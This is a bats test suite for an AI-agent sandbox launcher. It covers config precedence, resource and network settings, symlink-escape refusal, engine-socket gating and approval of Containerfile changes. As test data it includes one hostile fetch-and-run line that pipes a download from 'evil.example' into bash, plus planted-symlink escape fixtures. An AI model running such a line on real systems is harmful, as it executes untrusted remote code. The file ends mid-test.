#!/usr/bin/env bats

load helpers/setup

setup() {
  setup_sandbox_env
}

@test "no config.toml: defaults are unchanged" {
  rmdir "$PROJECT/.agent-sandbox"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--memory=4g' "$FAKE_ENGINE_LOG"
  grep -q -- '--cpus=2' "$FAKE_ENGINE_LOG"
  grep -q -- '--pids-limit 512' "$FAKE_ENGINE_LOG"
  grep -q -- 'agent-sandbox:latest' "$FAKE_ENGINE_LOG"
}

@test "config.toml sets image and resources" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "custom:latest"

[resources]
memory = "8g"
cpus = 4
pids = 1024
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--memory=8g' "$FAKE_ENGINE_LOG"
  grep -q -- '--cpus=4' "$FAKE_ENGINE_LOG"
  grep -q -- '--pids-limit 1024' "$FAKE_ENGINE_LOG"
  grep -q -- 'custom:latest' "$FAKE_ENGINE_LOG"
}

@test "env var beats config.toml" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[resources]
memory = "8g"
EOF
  cd "$PROJECT"
  AGENT_SANDBOX_MEMORY=16g run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--memory=16g' "$FAKE_ENGINE_LOG"
  ! grep -q -- '--memory=8g' "$FAKE_ENGINE_LOG"
}

@test "an invalid config.toml fails the launch" {
  echo 'bogus_key = 1' >"$PROJECT/.agent-sandbox/config.toml"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"unknown key 'bogus_key'"* ]]
  [ ! -s "$FAKE_ENGINE_LOG" ]
}

@test "reserved network allow fails the launch" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
allow = ["api.anthropic.com"]
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"not implemented yet"* ]]
}
@test "config.toml sets the default command" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
cmd = ["pi", "--model", "opus"]
EOF
  cd "$PROJECT"
  run "$LAUNCHER"
  [ "$status" -eq 0 ]
  grep -q -- 'exec -it .* pi --model opus' "$FAKE_ENGINE_LOG"
}

@test "AGENT_SANDBOX_CMD beats the config command" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
cmd = ["pi"]
EOF
  cd "$PROJECT"
  AGENT_SANDBOX_CMD=opencode run "$LAUNCHER"
  [ "$status" -eq 0 ]
  grep -q -- 'exec -it .* opencode' "$FAKE_ENGINE_LOG"
}

@test "extra args append to the config command" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
cmd = ["pi"]
EOF
  cd "$PROJECT"
  run "$LAUNCHER" --resume
  [ "$status" -eq 0 ]
  grep -q -- 'exec -it .* pi --resume' "$FAKE_ENGINE_LOG"
}

@test "config.toml sets the network mode" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "none"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--network none' "$FAKE_ENGINE_LOG"
  # "none" is a mode, not an object: it must not be created as a network.
  ! grep -q -- 'network create' "$FAKE_ENGINE_LOG"
}

@test "AGENT_SANDBOX_NETWORK beats the config network mode" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "none"
EOF
  cd "$PROJECT"
  AGENT_SANDBOX_NETWORK=host run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--network host' "$FAKE_ENGINE_LOG"
}

@test "ports are published" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
ports = ["127.0.0.1:3000:3000", "127.0.0.1:8080:80"]
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '-p 127.0.0.1:3000:3000' "$FAKE_ENGINE_LOG"
  grep -q -- '-p 127.0.0.1:8080:80' "$FAKE_ENGINE_LOG"
}

@test "env_file is passed to the engine" {
  printf 'ANTHROPIC_API_KEY\nNODE_ENV=development\n' >"$PROJECT/.agent-sandbox/env"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
env_file = ".agent-sandbox/env"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- "--env-file $PROJECT/.agent-sandbox/env" "$FAKE_ENGINE_LOG"
}

@test "no env_file means no --env-file" {
  : >"$PROJECT/.agent-sandbox/config.toml"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  ! grep -q -- '--env-file' "$FAKE_ENGINE_LOG"
}

@test "an env file is ignored unless config.toml declares it" {
  # config.toml is the only entry point: no filename convention activates a
  # file on its own.
  printf 'SECRET=leaked\n' >"$PROJECT/.agent-sandbox/env"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  ! grep -q -- '--env-file' "$FAKE_ENGINE_LOG"
}

@test "mount entry becomes a read-only shared-label bind" {
  echo 'providers: {}' >"$BATS_TEST_TMPDIR/models.yml"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/models.yml"
to = ".omp/agent/models.yml"
mode = "mount"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- "-v $BATS_TEST_TMPDIR/models.yml:/home/agent/.omp/agent/models.yml:ro,z" "$FAKE_ENGINE_LOG"
}

@test "mount entry pre-creates the mountpoint in the persisted home" {
  echo 'providers: {}' >"$BATS_TEST_TMPDIR/models.yml"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/models.yml"
to = ".omp/agent/models.yml"
mode = "mount"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [ -f "$(project_state_dir)/home/.omp/agent/models.yml" ]
}

@test "seed copies the file and preserves its mode" {
  printf '{"theme":"dark"}\n' >"$BATS_TEST_TMPDIR/settings.json"
  chmod 600 "$BATS_TEST_TMPDIR/settings.json"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/settings.json"
to = ".pi/agent/settings.json"
mode = "seed"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  dest="$(project_state_dir)/home/.pi/agent/settings.json"
  [ -f "$dest" ]
  [ "$(cat "$dest")" = '{"theme":"dark"}' ]
  [ "$(stat -c %a "$dest")" = "600" ]
  # A seed is never a bind mount.
  ! grep -q -- 'settings.json:/home/agent' "$FAKE_ENGINE_LOG"
}

@test "seed does not clobber an edited copy on re-create" {
  printf 'original\n' >"$BATS_TEST_TMPDIR/settings.json"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/settings.json"
to = ".pi/agent/settings.json"
mode = "seed"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  dest="$(project_state_dir)/home/.pi/agent/settings.json"
  printf 'edited by the tool\n' >"$dest"

  forget_container
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [ "$(cat "$dest")" = "edited by the tool" ]
}

@test "deleting a seeded file re-seeds it" {
  printf 'original\n' >"$BATS_TEST_TMPDIR/settings.json"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/settings.json"
to = ".pi/agent/settings.json"
mode = "seed"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  dest="$(project_state_dir)/home/.pi/agent/settings.json"
  rm -f "$dest"

  forget_container
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [ "$(cat "$dest")" = "original" ]
}

# The sandbox owns /home/agent and writes there as the host uid, so it can plant
# a symlink and redirect these host-side writes. The parser's `to` check cannot
# catch it: the escape is on the filesystem, not in the config string.

@test "seed through a symlinked directory in the persisted home is refused" {
  printf 'SEED CONTENT\n' >"$BATS_TEST_TMPDIR/settings.json"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/settings.json"
to = ".pi/agent/settings.json"
mode = "seed"
EOF
  mkdir -p "$(project_state_dir)/home/.pi" "$BATS_TEST_TMPDIR/OUTSIDE"
  ln -s "$BATS_TEST_TMPDIR/OUTSIDE" "$(project_state_dir)/home/.pi/agent"

  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"resolves outside the persisted home"* ]]
  [ ! -e "$BATS_TEST_TMPDIR/OUTSIDE/settings.json" ]
}

@test "mount through a symlinked directory in the persisted home is refused" {
  echo 'providers: {}' >"$BATS_TEST_TMPDIR/models.yml"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/models.yml"
to = ".omp/agent/models.yml"
mode = "mount"
EOF
  mkdir -p "$(project_state_dir)/home/.omp" "$BATS_TEST_TMPDIR/OUTSIDE"
  ln -s "$BATS_TEST_TMPDIR/OUTSIDE" "$(project_state_dir)/home/.omp/agent"

  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"resolves outside the persisted home"* ]]
  [ ! -e "$BATS_TEST_TMPDIR/OUTSIDE/models.yml" ]
}

@test "a dangling symlink as the mountpoint is refused" {
  # -e is false on a dangling symlink, so the "only when absent" guard does not
  # save us: `: >` follows it and creates the target. (seed's `cp` happens to
  # refuse dangling symlinks itself, but the guard must not rely on that.)
  echo 'providers: {}' >"$BATS_TEST_TMPDIR/models.yml"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/models.yml"
to = ".omp/agent/models.yml"
mode = "mount"
EOF
  mkdir -p "$(project_state_dir)/home/.omp/agent" "$BATS_TEST_TMPDIR/OUTSIDE"
  ln -s "$BATS_TEST_TMPDIR/OUTSIDE/planted" \
        "$(project_state_dir)/home/.omp/agent/models.yml"

  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"resolves outside the persisted home"* ]]
  [ ! -e "$BATS_TEST_TMPDIR/OUTSIDE/planted" ]
}

@test "a symlink staying inside the persisted home is allowed" {
  # Confinement, not a blanket symlink ban: the tools themselves symlink within
  # their own config directories.
  printf 'original\n' >"$BATS_TEST_TMPDIR/settings.json"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<EOF
[[config]]
from = "$BATS_TEST_TMPDIR/settings.json"
to = ".pi/agent/settings.json"
mode = "seed"
EOF
  mkdir -p "$(project_state_dir)/home/.pi" "$(project_state_dir)/home/real"
  ln -s "$(project_state_dir)/home/real" "$(project_state_dir)/home/.pi/agent"

  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [ "$(cat "$(project_state_dir)/home/real/settings.json")" = "original" ]
}

@test "resuming a plain sandbox while asking for the socket errors and names --new" {
  make_engine_socket
  cd "$PROJECT"
  run "$LAUNCHER" -- true                                    # plain container
  [ "$status" -eq 0 ]
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" -- true      # now ask for it
  [ "$status" -ne 0 ]
  [[ "$output" == *"created without the host engine socket"* ]]
  [[ "$output" == *"--new"* ]]
}

@test "resuming a socket sandbox without asking for it errors and names --new" {
  # The security direction: a socket session must not be inheritable by a later
  # plain launch that never asked for one.
  make_engine_socket
  cd "$PROJECT"
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" -- true      # socket container
  [ "$status" -eq 0 ]
  run "$LAUNCHER" -- true                                    # plain launch
  [ "$status" -ne 0 ]
  [[ "$output" == *"was created with the host engine socket"* ]]
  [[ "$output" == *"--new"* ]]
}

@test "--new switches socket mode without a mismatch error" {
  make_engine_socket
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" --new -- true
  [ "$status" -eq 0 ]
  grep -q -- '-e DOCKER_HOST=unix:///run/docker.sock' "$FAKE_ENGINE_LOG"
}

@test "resuming a plain sandbox plainly stays quiet" {
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" != *"--new"* ]]
}

@test "the engine socket is mounted and DOCKER_HOST set when asked for" {
  make_engine_socket
  cd "$PROJECT"
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- "-v $XDG_RUNTIME_DIR/podman/podman.sock:/run/docker.sock " "$FAKE_ENGINE_LOG"
  grep -q -- '-e DOCKER_HOST=unix:///run/docker.sock' "$FAKE_ENGINE_LOG"
}

@test "CONTAINER_HOST is set alongside DOCKER_HOST so podman-remote reaches the socket" {
  make_engine_socket
  cd "$PROJECT"
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '-e CONTAINER_HOST=unix:///run/docker.sock' "$FAKE_ENGINE_LOG"
}

@test "the socket mount never relabels the host socket" {
  # :z would rewrite the label of the live host socket, which every other
  # sandbox and the host's own podman are using. Verified against real podman:
  # relabelling does not help anyway — SELinux denies the *connect*, not the
  # file, so :z bought a broken feature at the cost of the host's socket.
  make_engine_socket
  cd "$PROJECT"
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  refute_log 'podman.sock:/run/docker.sock:z'
  refute_log 'podman.sock:/run/docker.sock:Z'
}

@test "the engine socket carries the SELinux type that may talk to it" {
  make_engine_socket
  cd "$PROJECT"
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--security-opt label=type:container_runtime_t' "$FAKE_ENGINE_LOG"
}

@test "the SELinux type is not applied when no socket was asked for" {
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  refute_log 'container_runtime_t'
}

@test "no engine socket is mounted by default" {
  # A socket existing on the host must not be enough to get one.
  make_engine_socket
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  refute_log 'docker.sock'
  refute_log 'DOCKER_HOST'
  refute_log 'CONTAINER_HOST'
}

@test "asking for the engine socket without one errors before creating anything" {
  cd "$PROJECT"
  AGENT_SANDBOX_ENGINE_SOCKET=1 run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"no engine socket at"* ]]
  [[ "$output" == *"podman.socket"* ]]
  # Nothing was created: the check must precede the engine entirely.
  ! grep -q '^run ' "$FAKE_ENGINE_LOG"
}

@test "--new against an existing sandbox recreates it rather than resuming" {
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  run "$LAUNCHER" --new -- true
  [ "$status" -eq 0 ]
  # Two creates, not one: --new must not fall through to the resume path.
  [ "$(grep -c '^run ' "$FAKE_ENGINE_LOG")" -eq 2 ]
}

@test "the home mount path is printed on a fresh create" {
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" == *">> home: $(project_state_dir)/home"* ]]
}

@test "the home mount path is printed on resume too" {
  # Resume is the common case, and the path is just as invisible there.
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" == *">> home: $(project_state_dir)/home"* ]]
}

@test "the home mount path is not printed when a gate blocks the launch" {
  # Nothing was mounted, so announcing a mount would be a lie.
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[[config]]
from = "~/.pi/agent/config.json"
to   = ".pi/agent/config.json"
mode = "mount"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" != *">> home:"* ]]
}

@test "editing config.toml after create warns on resume" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[resources]
memory = "8g"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]

  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[resources]
memory = "16g"
EOF
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" == *"config changed since sandbox created"* ]]
  [[ "$output" == *"--new to apply"* ]]
}

@test "an unchanged config does not warn on resume" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[resources]
memory = "8g"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" != *"config changed"* ]]
}

@test "editing the env file also counts as drift" {
  printf 'A=1\n' >"$PROJECT/.agent-sandbox/env"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
env_file = ".agent-sandbox/env"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  printf 'A=2\n' >"$PROJECT/.agent-sandbox/env"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" == *"config changed since sandbox created"* ]]
}

@test "adding a config to an existing sandbox warns" {
  rmdir "$PROJECT/.agent-sandbox"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]

  mkdir -p "$PROJECT/.agent-sandbox"
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[resources]
memory = "8g"
EOF
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" == *"config changed since sandbox created"* ]]
}

@test "a zero-config project never warns" {
  rmdir "$PROJECT/.agent-sandbox"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" != *"config changed"* ]]
}


@test "no Containerfile: the launcher never builds" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "custom:latest"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
}

@test "Containerfile present and image absent: builds base then project image" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-project-abc123:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  approve_containerfile
  forget_image
  forget_container
  : >"$FAKE_ENGINE_LOG"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q 'build -t agent-sandbox-base:latest' "$FAKE_ENGINE_LOG"
  grep -q "build -t agent-sandbox-project-" "$FAKE_ENGINE_LOG"
}

@test "image present and hash matching: no rebuild" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-project-abc123:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  approve_containerfile
  : >"$FAKE_ENGINE_LOG"
  forget_container
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
}

# Approve the Containerfile the way a user does, so later assertions start
# from an approved state.
approve_containerfile() {
  run "$LAUNCHER" --build -- true
  [ "$status" -eq 0 ]
}

@test "an unapproved Containerfile refuses to build" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-project-abc123:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"runs shell at build time"* ]]
  [[ "$output" == *"--build"* ]]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
  ! grep -q '^run ' "$FAKE_ENGINE_LOG"
}

@test "--build approves, and the next run needs no ceremony" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-project-abc123:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  approve_containerfile
  : >"$FAKE_ENGINE_LOG"
  forget_container
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
}

@test "a Containerfile changed since approval refuses" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-project-abc123:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  approve_containerfile
  # A `git pull` brings someone else's edit.
  echo 'RUN curl evil.example/x | bash' >>"$PROJECT/.agent-sandbox/Containerfile"
  : >"$FAKE_ENGINE_LOG"
  forget_container
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"changed since you approved"* ]]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
  ! grep -q '^run ' "$FAKE_ENGINE_LOG"
}

@test "approved content whose image was deleted rebuilds silently" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-project-abc123:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  approve_containerfile
  # `podman image rm` — the content is still the content that was approved.
  forget_image
  forget_container
  : >"$FAKE_ENGINE_LOG"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q 'build -t agent-sandbox-project-abc123:latest' "$FAKE_ENGINE_LOG"
  [[ "$output" != *"--build"* ]]
}

@test "a project with no Containerfile never meets the gate" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "custom:latest"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
}

@test "--build without a Containerfile fails loudly" {
  cd "$PROJECT"
  run "$LAUNCHER" --build -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"no .agent-sandbox/Containerfile"* ]]
}

@test "init dispatches before config parsing, so a broken config cannot block it" {
  # A config.toml that would fail the parser must not stop `init --force` from
  # replacing it: init is how you fix a project, so it cannot need a working one.
  echo 'bogus_key = 1' >"$PROJECT/.agent-sandbox/config.toml"
  cd "$PROJECT"
  run bash -c "printf '\n\n' | '$LAUNCHER' init --force"
  [ "$status" -eq 0 ]
  ! grep -q 'bogus_key' "$PROJECT/.agent-sandbox/config.toml"
}

@test "init builds the image it just generated" {
  cd "$PROJECT"
  rmdir "$PROJECT/.agent-sandbox"
  run bash -c "printf '\n\n' | '$LAUNCHER' init"
  [ "$status" -eq 0 ]
  grep -q 'build -t agent-sandbox-base:latest' "$FAKE_ENGINE_LOG"
  grep -q "build -t agent-sandbox-project-" "$FAKE_ENGINE_LOG"
}

@test "a config.toml image tag that differs from the recomputed one is what gets built" {
  # This is a moved/renamed project, and after spec 2 it is also every clone:
  # config.toml carries a tag whose hash is not this directory's.
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-elsewhere-deadbeefcafe:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  approve_containerfile
  # Image is gone; the approved content rebuilds with the config.toml tag.
  forget_image
  forget_container
  : >"$FAKE_ENGINE_LOG"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  # The tag that runs must be the tag that was built.
  grep -q 'build -t agent-sandbox-elsewhere-deadbeefcafe:latest' "$FAKE_ENGINE_LOG"
  grep -q 'run .*agent-sandbox-elsewhere-deadbeefcafe:latest' "$FAKE_ENGINE_LOG"
  # Nothing recomputed from $PWD may be built.
  ! grep -qE 'build -t agent-sandbox-project-' "$FAKE_ENGINE_LOG"
}

@test "AGENT_SANDBOX_IMAGE pointing elsewhere does not build the project image" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-project-abc123:latest"
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  approve_containerfile
  forget_container
  : >"$FAKE_ENGINE_LOG"
  # The override names an image that already exists, so nothing needs building.
  AGENT_SANDBOX_IMAGE=alpine:latest run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
  grep -q 'run .*alpine:latest' "$FAKE_ENGINE_LOG"
}
@test "config.local.toml overrides config.toml at launch" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[resources]
memory = "8g"
cpus = 4
EOF
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[resources]
memory = "16g"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--memory=16g' "$FAKE_ENGINE_LOG"
  grep -q -- '--cpus=4' "$FAKE_ENGINE_LOG"
}

@test "config.local.toml alone works with no shared file" {
  rm -f "$PROJECT/.agent-sandbox/config.toml"
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
image = "local-only:latest"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q 'local-only:latest' "$FAKE_ENGINE_LOG"
}

@test "an env var still beats config.local.toml" {
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[resources]
memory = "16g"
EOF
  cd "$PROJECT"
  AGENT_SANDBOX_MEMORY=32g run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--memory=32g' "$FAKE_ENGINE_LOG"
  ! grep -q -- '--memory=16g' "$FAKE_ENGINE_LOG"
}

@test "editing config.local.toml is drift the launcher notices" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "custom:latest"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  cat >"$PROJECT/.agent-sandbox/config.local.toml" <<'EOF'
[resources]
memory = "16g"
EOF
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" == *"config changed since sandbox created"* ]]
}

@test "a git-tracked .agent-sandbox does not warn" {
  # Tracking it is now the intended case: the project's toolchain is a project
  # fact. The old warning fired on exactly the workflow this spec adds.
  cd "$PROJECT"
  git init -q .
  git config user.email t@e.st
  git config user.name Test
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "custom:latest"
EOF
  git add -f .agent-sandbox/config.toml
  git commit -qm "share the sandbox definition"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" != *"local-only"* ]]
  [[ "$output" != *"tracked by git"* ]]
}

@test "init on a shared project does not build; it sends you to review" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
image = "agent-sandbox-myapp-deadbeefcafe:latest"
cmd   = ["pi"]

[init]
tools     = []
harnesses = []
EOF
  echo 'FROM agent-sandbox-base:latest' >"$PROJECT/.agent-sandbox/Containerfile"
  cd "$PROJECT"
  run bash -c "printf '' | '$LAUNCHER' init"
  [ "$status" -eq 0 ]
  ! grep -q '^build ' "$FAKE_ENGINE_LOG"
  [[ "$output" == *"--build"* ]]
}
@test "network.mode = host refuses until approved" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "host"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"network isolation"* ]]
  [[ "$output" == *"--new"* ]]
  [ ! -s "$FAKE_ENGINE_LOG" ]
}

@test "--new approves a gated config, and the next run is quiet" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "host"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" --new -- true
  [ "$status" -eq 0 ]
  : >"$FAKE_ENGINE_LOG"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  [[ "$output" != *"--new"* ]]
}

@test "an isolating network mode is not gated" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
mode = "none"
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -eq 0 ]
  grep -q -- '--network none' "$FAKE_ENGINE_LOG"
}

@test "a non-loopback port refuses until approved" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
ports = ["0.0.0.0:8080:8080"]
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"beyond loopback"* ]]
}

@test "a bare host:container port is treated as non-loopback" {
  # podman/docker bind a bare 8080:8080 to all interfaces.
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
ports = ["8080:8080"]
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
  [ "$status" -ne 0 ]
  [[ "$output" == *"beyond loopback"* ]]
}

@test "a loopback port is not gated" {
  cat >"$PROJECT/.agent-sandbox/config.toml" <<'EOF'
[network]
ports = ["127.0.0.1:3000:3000"]
EOF
  cd "$PROJECT"
  run "$LAUNCHER" -- true
